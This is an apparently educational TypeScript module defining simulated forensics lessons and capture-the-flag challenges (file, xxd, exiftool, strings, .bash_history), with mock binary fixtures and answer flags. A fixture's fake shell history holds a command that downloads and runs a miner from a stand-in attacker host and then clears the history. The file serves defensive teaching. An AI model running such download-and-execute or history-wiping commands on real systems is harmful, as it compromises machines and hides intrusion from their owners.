// Forensika yönalişi: dalillarni tahlil qilişning boşlang'ich qadamlari (hammasi simulyatsiya)
import type { Tree } from '../terminal/fs';
import type { Challenge, Check, Lesson, Text } from './recruit';

const t = (uz: string, en: string, ru: string): Text => ({ uz, en, ru });

const lesson = (
  id: string, command: string, full: string, syntax: string, what: Text, when: Text, task: Text,
  setup: Tree, check: Check, extra: Pick<Lesson, 'group'> = {},
): Lesson => ({ id, command, full, syntax, what, when, task, setup, check, ...extra });

const challenge = (id: string, difficulty: 1 | 2 | 3, points: number, title: Text, story: Text, task: Text, setup: Tree, hints: Text[], check: Check): Challenge => ({
  id, difficulty, points, title, story, task, setup, hints, check,
});

const out = (r: { output: string }) => r.output.trim();
const first = (line: string) => line.trim().split(/\s+/)[0];

// Soxta "ikkilik" fayllar: boshlanishidagi baytlar (magic) fayl turini aniqlaydi
const EXE = 'MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00\x00\x00 This program cannot be run in DOS mode\x00\x00 C2=https://c2.bad.example/ping \x00\x01\x02';
const PNG = (extra = '') => `\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x01\x00${extra}\x00\x00`;
const lab = (extra: Tree = {}): Tree => ({
  'holiday.jpg': PNG(), 'invoice.pdf': EXE, 'notes.txt': 'remember to call ann\n',
  'photo.png': PNG('\nEXIF:Author=Mallory\nEXIF:Camera=PhoneX 12\nEXIF:GPS=41.311, 69.240\nEXIF:Date=2026:12:01 03:14:07\n'),
  'tool.bin': EXE, ...extra,
});

export const forensicsLessons: Lesson[] = [
  lesson('file', 'file', 'real file type', 'file holiday.jpg',
    t('Fayl nomi yolğon gapirişi mumkin: «holiday.jpg» aslida boşqa narsa bölib çiqadi. file buyrug\'i nomga emas, fayl BOŞIDAGI baytlarga (magic number) qarab haqiqiy turni aytadi.', 'A file name can lie: "holiday.jpg" may be something else. The file command ignores the name and reads the first bytes (the magic number) to tell the real type.', 'Имя файла может лгать: «holiday.jpg» может оказаться чем-то другим. Команда file смотрит не на имя, а на первые байты (magic number) и называет настоящий тип.'),
    t('Hujumçilar zararli dasturni rasm yoki PDF qiyofasida yashiradi.', 'Attackers disguise malware as a picture or a PDF.', 'Злоумышленники маскируют вредонос под картинку или PDF.'),
    t('holiday.jpg ning haqiqiy turini aniqlang.', 'Find out the real type of holiday.jpg.', 'Определите настоящий тип holiday.jpg.'),
    lab(), (_s, line, r) => r.ok && first(line) === 'file' && out(r) === 'holiday.jpg: PNG image data'),
  lesson('xxd', 'xxd', 'hex dump', 'xxd invoice.pdf | head -1',
    t('xxd faylni o\'n oltilik (hex) ko\'rinişda çiqaradi: har bir bayt ikki belgi. Fayl turi birinçi baytlarda yashiringan: 4d5a — «MZ», ya\'ni Windows dasturi; 89504e47 — PNG; 504b — ZIP.', 'xxd prints a file in hexadecimal: two characters per byte. The type hides in the first bytes: 4d5a is "MZ", a Windows program; 89504e47 is PNG; 504b is ZIP.', 'xxd выводит файл в шестнадцатеричном виде: два символа на байт. Тип спрятан в первых байтах: 4d5a — «MZ», программа Windows; 89504e47 — PNG; 504b — ZIP.'),
    t('Forensikada fayl sarlavhasini qo\'lda o\'qiş «file» yolğon aytganda ham yordam beradi.', 'Reading the header by hand helps in forensics even when tools disagree.', 'Ручное чтение заголовка в форензике помогает, даже когда утилиты расходятся.'),
    t('invoice.pdf ning birinçi qatorini hex ko\'rinişda çiqaring.', 'Print the first hex line of invoice.pdf.', 'Выведите первую hex-строку invoice.pdf.'),
    lab(), (_s, line, r) => r.ok && /xxd\s+invoice\.pdf/.test(line) && /head\s+-1|head\s+-n\s*1/.test(line) && out(r).startsWith('00000000: 4d5a')),
  lesson('exif', 'exiftool', 'metadata', 'exiftool photo.png',
    t('Rasm va hujjatlar ichida ko\'rinmas ma\'lumot saqlanadi: muallif, kamera modeli, sana, hatto GPS koordinatalar. exiftool shuni o\'qiydi.', 'Pictures and documents carry invisible data: author, camera model, date and even GPS coordinates. exiftool reads it.', 'В картинках и документах хранятся невидимые данные: автор, модель камеры, дата и даже GPS-координаты. exiftool их читает.'),
    t('Rasm qaerda va kim tomonidan olinganini aniqlaşda; shu sababli yuborişdan oldin metama\'lumotlarni tozalang.', 'To learn where and by whom a picture was taken; that is why you strip metadata before sharing.', 'Чтобы узнать, где и кем сделан снимок; поэтому метаданные чистят перед отправкой.'),
    t('photo.png ning muallifini (Author) toping.', 'Find the Author of photo.png.', 'Найдите автора (Author) photo.png.'),
    lab(), (_s, line, r) => r.ok && first(line) === 'exiftool' && /Author\s+: Mallory/.test(out(r)), { group: 'metadata' }),
  lesson('gps', 'exiftool | grep', 'filter metadata', 'exiftool photo.png | grep GPS',
    t('Natija uzun bölsa, grep bilan keraklisini ajrating. GPS qatori suratning aniq joyini körsatadi — maxfiylik uçun xavfli.', 'When output is long, filter it with grep. The GPS line shows exactly where the picture was taken, which is a privacy risk.', 'Если вывод длинный, отфильтруйте его grep. Строка GPS показывает точное место съёмки — риск для приватности.'),
    t('Dalilni aniqlaşda va o\'z suratlaringiz xavfsizligini tekşirişda.', 'To pin down evidence and to check how safe your own photos are.', 'Чтобы установить улику и проверить безопасность собственных фото.'),
    t('photo.png ning faqat GPS qatorini çiqaring.', 'Print only the GPS line of photo.png.', 'Выведите только строку GPS файла photo.png.'),
    lab(), (_s, line, r) => r.ok && /exiftool\s+photo\.png/.test(line) && /grep/.test(line) && out(r) === 'GPS                            : 41.311, 69.240', { group: 'metadata' }),
  lesson('strings', 'strings', 'readable text in binaries', 'strings tool.bin',
    t('Ikkilik faylda ham oddiy matn bölaklari qoladi: URL, parol, xato xabarlari. strings şularni ajratib beradi. Zararli dastur qaysi serverga ulanişini köpincha şu yöl bilan bilamiz.', 'A binary file still holds chunks of plain text: URLs, passwords, error messages. strings pulls them out. This is often how we learn which server a malware talks to.', 'В бинарном файле остаются куски обычного текста: URL, пароли, сообщения об ошибках. strings их вытаскивает. Так часто узнают, к какому серверу обращается вредонос.'),
    t('Zararli dasturni ishga tushirmasdan tahlil qilişning eng xavfsiz birinçi qadami.', 'The safest first step of analysing malware without running it.', 'Самый безопасный первый шаг анализа вредоноса без запуска.'),
    t('tool.bin ichidagi o\'qiladigan matnni çiqaring.', 'Print the readable text inside tool.bin.', 'Выведите читаемый текст из tool.bin.'),
    lab(), (_s, line, r) => r.ok && first(line) === 'strings' && out(r).includes('C2=https://c2.bad.example/ping'), { group: 'hidden' }),
  lesson('stringsgrep', 'strings | grep', 'find the needle', 'strings tool.bin | grep https',
    t('strings natijasini grep ga berib, faqat havolalarni (https) ajrating. Bu — indikator topişning (IoC) eng oddiy usuli: zararli server manzili xavfsizlik jamoasiga yuboriladi.', 'Feed strings into grep to keep only links (https). This is the simplest way to find an indicator of compromise (IoC): the malicious server address goes to the security team.', 'Передайте вывод strings в grep, оставив только ссылки (https). Это простейший способ найти индикатор компрометации (IoC): адрес вредоносного сервера уходит в команду безопасности.'),
    t('Hodisa hisobotiga «zararli manzil»ni yozişda.', 'To record the "malicious address" in an incident report.', 'Чтобы внести «вредоносный адрес» в отчёт об инциденте.'),
    t('tool.bin ichidan https bilan boşlanuvçi manzilni toping.', 'Find the https address hidden in tool.bin.', 'Найдите адрес с https внутри tool.bin.'),
    lab(), (_s, line, r) => r.ok && /strings\s+tool\.bin/.test(line) && /grep/.test(line) && out(r) === 'C2=https://c2.bad.example/ping', { group: 'hidden' }),
  lesson('history', '.bash_history', 'what did they type', 'cat .bash_history',
    t('Linux har bir foydalanuvçi yozgan buyruqlarni .bash_history faylida saqlaydi. Nuqta bilan boşlangani uçun ls da körinmaydi (ls -a kerak). Kirib olgan hujumçi nima qilganini şu yerdan ko\'rsa böladi.', 'Linux keeps every command a user typed in .bash_history. The leading dot hides it from plain ls (use ls -a). What an intruder did is often visible right there.', 'Linux хранит все введённые пользователем команды в .bash_history. Из-за точки файл не виден в обычном ls (нужен ls -a). Что делал взломщик, часто видно именно там.'),
    t('Hodisa tekşiruvida «hujumçi serverda nima qildi?» savoliga javob beradi.', 'It answers "what did the intruder do on the server?" during an investigation.', 'Отвечает на вопрос «что взломщик делал на сервере?» при расследовании.'),
    t('.bash_history ni o\'qing.', 'Read .bash_history.', 'Прочитайте .bash_history.'),
    lab({ '.bash_history': 'whoami\nid\nwget http://c2.bad.example/miner\nchmod +x miner\n./miner &\nhistory -c\n' }), (_s, line, r) => r.ok && /cat\s+\.bash_history/.test(line) && out(r).includes('wget http://c2.bad.example/miner'), { group: 'hidden' }),
];

const FLAG = { disguised: 'CT{holiday_jpg}', author: 'CT{mallory}', payload: 'CT{str1ngs_r3v34l}' };

export const forensicsChallenges: Challenge[] = [
  challenge('disguised', 1, 150,
    t('Yolg\'on kengaytma', 'The lying extension', 'Лживое расширение'),
    t('Xodim elektron pochtadan uç fayl oldi. Birining nomi «rasm», lekin u ishga tushmoqchi bölgan dasturga o\'xşaydi.', 'An employee received three files by email. One is named like a picture but behaves like a program.', 'Сотрудник получил по почте три файла. Один назван как картинка, но ведёт себя как программа.'),
    t('Haqiqiy turi nomiga mos kelmaydigan faylni toping; nuqtani _ ga almaştirib yuboring: report.pdf → submit CT{report_pdf}.', 'Find the file whose real type does not match its name and send it with the dot as _: report.pdf becomes submit CT{report_pdf}.', 'Найдите файл, чей настоящий тип не совпадает с именем, и отправьте его с _ вместо точки: report.pdf → submit CT{report_pdf}.'),
    { 'holiday.jpg': EXE, 'cat.png': PNG(), 'notes.txt': 'meeting at 10\n' },
    [t('file *', 'file *', 'file *')],
    (_s, line) => line === `submit ${FLAG.disguised}`),
  challenge('author', 2, 250,
    t('Rasm kim tomonidan?', 'Who took the photo?', 'Кто снял фото?'),
    t('Anonim tahdid xati bilan bir rasm kelgan. Rasm ichidagi izlar muallifni oşkor qilişi mumkin.', 'An anonymous threat arrived with a photo. The traces inside the picture may give the author away.', 'К анонимной угрозе приложена фотография. Следы внутри снимка могут выдать автора.'),
    t('threat.png muallifini (Author) toping va kichik harfda yuboring: submit CT{ism}.', 'Find the Author of threat.png and send it in lower case: submit CT{name}.', 'Найдите автора (Author) threat.png и отправьте строчными: submit CT{имя}.'),
    { 'threat.png': PNG('\nEXIF:Author=Mallory\nEXIF:Camera=PhoneX 12\nEXIF:GPS=41.311, 69.240\n'), 'decoy.png': PNG('\nEXIF:Author=Unknown\n') },
    [t('exiftool threat.png', 'exiftool threat.png', 'exiftool threat.png')],
    (_s, line) => line === `submit ${FLAG.author}`),
  challenge('payload', 2, 300,
    t('Yashirin kalit', 'The hidden key', 'Скрытый ключ'),
    t('Shubhali update.bin ni ishga tushirmasdan tahlil qiling: dastur yaratuvçisi ichida kalit qoldirgan.', 'Analyse the suspicious update.bin without running it: its author left a key inside.', 'Проанализируйте подозрительный update.bin, не запуская его: автор оставил внутри ключ.'),
    t('Fayl ichidagi CT{...} kalitini toping va yuboring: submit CT{...}', 'Find the CT{...} key inside the file and send it: submit CT{...}', 'Найдите ключ CT{...} внутри файла и отправьте: submit CT{...}'),
    { 'update.bin': `${EXE}\x00\x07\x00key=${FLAG.payload}\x00\xfe\xff\x00\x01 padding` },
    [t('strings update.bin | grep CT', 'strings update.bin | grep CT', 'strings update.bin | grep CT')],
    (_s, line) => line === `submit ${FLAG.payload}`),
];

export const forensicsPlayground: Tree = lab({ 'readme.txt': 'Forensics lab: file, xxd, strings, exiftool on the evidence here. Type help.\n' });
